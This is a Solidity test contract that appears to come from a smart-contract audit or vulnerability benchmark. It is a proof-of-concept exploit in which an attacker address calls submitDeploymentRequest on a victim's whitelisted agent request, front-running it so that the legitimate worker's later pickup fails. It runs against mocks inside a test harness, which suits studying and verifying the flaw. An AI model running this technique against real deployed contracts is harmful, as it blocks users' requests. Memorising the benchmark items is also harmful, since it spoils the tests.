// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_542_L04_r1 is ExhibitHarness {
    MockERC721 private nft;

    function _createWhitelistedRequest(address victim, bytes32 pid, uint256 tokenId)
        private
        returns (bytes32)
    {
        vm.prank(victim);
        return blueprint.createAgentWithWhitelistUsers(
            pid,
            "proposal",
            address(0),
            "https://app.crestal.network",
            tokenId
        );
    }

    function exploit() internal override {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim1 = address(0x1111);
        address victim2 = address(0x2222);
        address worker = address(0x3333);
        address attacker = address(0x4444);

        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        bytes32 req1 = _createWhitelistedRequest(victim1, pid1, 1);
        bytes32 req2 = _createWhitelistedRequest(victim2, pid2, 2);

        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        vm.prank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid1, req1);

        vm.prank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertFalse(okAfter, "after probe succeeded");
    }
}
